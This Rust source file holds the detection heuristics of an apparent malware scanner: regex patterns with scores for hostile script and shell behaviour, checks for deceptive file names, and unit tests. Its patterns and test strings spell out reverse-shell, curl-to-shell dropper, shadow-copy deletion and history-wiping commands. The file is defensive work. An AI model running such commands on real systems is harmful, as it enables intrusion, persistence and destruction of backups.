//! File-name and content heuristics. Same patterns and points as `waregone/scanner.py`
//! (SCRIPT_PATTERNS, DOUBLE_EXT), `waregone/detect/elfscan.py` (SHELL_PATTERNS) and the
//! file-name part of `waregone/system/masquerade.py::file_hits`.

use crate::filetype::Kind;
use regex::bytes::Regex as BytesRegex;
use regex::Regex;
use std::sync::LazyLock;

pub struct Pattern {
    pub rx: BytesRegex,
    pub points: u32,
    pub why: &'static str,
}

fn pats(list: &[(&str, u32, &'static str)]) -> Vec<Pattern> {
    list.iter()
        .map(|&(rx, points, why)| Pattern {
            rx: BytesRegex::new(rx).expect("valid pattern"),
            points,
            why,
        })
        .collect()
}

/// Script content patterns. All case-insensitive. `(?-u)`: work on raw bytes like Python.
pub static SCRIPT_PATTERNS: LazyLock<Vec<Pattern>> = LazyLock::new(|| {
    pats(&[
        (
            r"(?i-u)powershell[^\n]{0,80}-e(nc(odedcommand)?)?\s",
            30,
            "PowerShell encoded command",
        ),
        (r"(?i-u)FromBase64String", 10, "Base64 decoding in script"),
        (
            r"(?i-u)Invoke-Expression|\bIEX\b",
            20,
            "Dynamic code execution (IEX)",
        ),
        (
            r"(?i-u)vssadmin(\.exe)?\s+delete\s+shadows",
            50,
            "Deletes shadow copies (ransomware behaviour)",
        ),
        (
            r"(?i-u)wbadmin\s+delete\s+catalog",
            40,
            "Deletes backup catalog",
        ),
        (
            r"(?i-u)bcdedit[^\n]{0,40}recoveryenabled\s+no",
            40,
            "Disables Windows recovery",
        ),
        (
            r"(?i-u)AutoOpen|Document_Open|Workbook_Open",
            15,
            "Office macro auto-run",
        ),
    ])
});

/// Linux shell patterns. Only the first one is case-insensitive (as in Python).
pub static SHELL_PATTERNS: LazyLock<Vec<Pattern>> = LazyLock::new(|| {
    pats(&[
        (
            r"(?i-u)(curl|wget)\b[^\n|;]{0,200}\|\s*(sudo\s+)?(ba|z|da)?sh\b",
            35,
            "Download piped to shell (curl|sh dropper)",
        ),
        (
            r"(?-u)chmod\s+(\+x|[0-7]?[0-7]*7[0-7]*)\s+[^\n]{0,40}/(tmp|dev/shm|var/tmp)/",
            25,
            "Makes a file in /tmp executable",
        ),
        (
            r"(?-u)history\s+-c|unset\s+HISTFILE|HISTFILE=/dev/null|rm\s+(-\w+\s+)*\S*\.bash_history",
            25,
            "Wipes shell history",
        ),
        (
            r"(?-u)>>?\s*\S*authorized_keys",
            30,
            "Writes to ssh authorized_keys",
        ),
        (r"(?-u)/dev/tcp/", 40, "Reverse shell via /dev/tcp"),
        (
            r"(?-u)bash\s+-i\s*>&|\bnc(at)?\b[^\n]{0,40}\s-e\s*/bin/(ba)?sh",
            40,
            "Reverse shell command",
        ),
        (
            r"(?-u)stratum\+(tcp|ssl)://",
            40,
            "Cryptominer pool URL (stratum)",
        ),
        (
            r"(?-u)/etc/ld\.so\.preload",
            40,
            "Writes /etc/ld.so.preload (rootkit)",
        ),
        (
            r"(?-u)(crontab\s+-|>>?\s*/etc/cron|/var/spool/cron)",
            20,
            "Installs a cron job",
        ),
        (
            r"(?-u)systemctl\s+enable|>\s*/etc/systemd/system/",
            15,
            "Installs a systemd service",
        ),
    ])
});

/// How much a script pattern counts in each kind (0 = not applied).
pub fn pattern_weight(kind: Kind) -> f64 {
    match kind {
        Kind::Script => 1.0,
        Kind::Text | Kind::Pe => 0.5,
        Kind::Source => 0.2,
        _ => 0.0,
    }
}

/// How much a shell pattern counts in each kind (0 = not applied).
pub fn shell_weight(kind: Kind) -> f64 {
    match kind {
        Kind::Script => 1.0,
        Kind::Text => 0.5,
        Kind::Source => 0.2,
        _ => 0.0,
    }
}

/// How much a YARA rule counts in each kind, unless its `full_context` meta names the kind.
pub fn yara_weight(kind: Kind) -> f64 {
    match kind {
        Kind::Text => 0.5,
        Kind::Source | Kind::Skip => 0.2,
        _ => 1.0,
    }
}

/// Kinds where reduced points alone never reach "suspicious".
pub fn capped(kind: Kind) -> bool {
    matches!(kind, Kind::Source | Kind::Skip | Kind::Text)
}

/// Python's `int(round(x))`: round half to even.
pub fn py_round(x: f64) -> i64 {
    x.round_ties_even() as i64
}

static DOUBLE_EXT: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\.(pdf|docx?|xlsx?|jpg|png|txt)\.(exe|scr|js|vbs|bat|cmd|ps1|hta)$").unwrap()
});

pub fn double_extension(name: &str) -> bool {
    DOUBLE_EXT.is_match(name.rsplit('!').next().unwrap_or(name))
}

pub const RLO: char = '\u{202E}';

/// File-name tricks: right-to-left override and an extension hidden behind spaces.
pub fn name_hits(name: &str) -> Vec<(u32, String)> {
    let mut hits = Vec::new();
    let last = name.rsplit('!').next().unwrap_or(name).replace('\\', "/");
    let base = last.rsplit('/').next().unwrap_or(&last);
    let low = base.to_lowercase();
    if base.contains(RLO) {
        hits.push((
            60,
            "File name has a right-to-left override character (hides the real extension)"
                .to_string(),
        ));
    }
    if let Some((stem, ext)) = low.rsplit_once('.') {
        let risky = ["exe", "scr", "com", "bat", "cmd", "js", "vbs", "ps1", "hta"];
        if risky.contains(&ext) && stem.ends_with("   ") && stem.trim().contains('.') {
            hits.push((
                40,
                "File name hides its extension behind many spaces".to_string(),
            ));
        }
    }
    hits
}

#[cfg(test)]
mod tests {
    use super::*;

    fn hits(table: &[Pattern], data: &[u8]) -> Vec<&'static str> {
        table
            .iter()
            .filter(|p| p.rx.is_match(data))
            .map(|p| p.why)
            .collect()
    }

    #[test]
    fn script_patterns() {
        assert_eq!(
            hits(&SCRIPT_PATTERNS, b"VSSADMIN.exe  Delete Shadows /all"),
            vec!["Deletes shadow copies (ransomware behaviour)"]
        );
        assert_eq!(
            hits(&SCRIPT_PATTERNS, b"powershell -nop -enc SQBFAFgA"),
            vec!["PowerShell encoded command"]
        );
        assert!(
            hits(&SCRIPT_PATTERNS, b"powershell\n-enc x").is_empty(),
            "no newline between"
        );
        assert_eq!(
            hits(&SCRIPT_PATTERNS, b"x | iex"),
            vec!["Dynamic code execution (IEX)"]
        );
        assert!(hits(&SCRIPT_PATTERNS, b"suffix").is_empty());
    }

    #[test]
    fn shell_patterns() {
        assert_eq!(
            hits(&SHELL_PATTERNS, b"curl -s http://x/y | sudo bash"),
            vec!["Download piped to shell (curl|sh dropper)"]
        );
        assert_eq!(
            hits(&SHELL_PATTERNS, b"bash -i >& /dev/tcp/1.2.3.4/4444 0>&1").len(),
            2
        );
        assert_eq!(
            hits(&SHELL_PATTERNS, b"chmod 755 /tmp/x && chmod +x /tmp/y"),
            vec!["Makes a file in /tmp executable"]
        );
        assert!(
            hits(&SHELL_PATTERNS, b"SYSTEMCTL ENABLE foo").is_empty(),
            "case-sensitive"
        );
        assert_eq!(
            hits(
                &SHELL_PATTERNS,
                &[b'/', b'd', b'e', b'v', b'/', b't', b'c', b'p', b'/', 0xff]
            )
            .len(),
            1
        );
    }

    #[test]
    fn names() {
        assert!(double_extension("invoice.pdf.exe"));
        assert!(double_extension("a.zip!Report.DOCX.js"));
        assert!(!double_extension("setup.exe"));
        assert_eq!(name_hits("photo\u{202E}gpj.exe").len(), 1);
        assert_eq!(name_hits("report.pdf      .exe").len(), 1);
        assert!(name_hits("normal.exe").is_empty());
    }

    #[test]
    fn rounding_like_python() {
        assert_eq!(py_round(12.5), 12);
        assert_eq!(py_round(13.5), 14);
        assert_eq!(py_round(4.0), 4);
    }
}
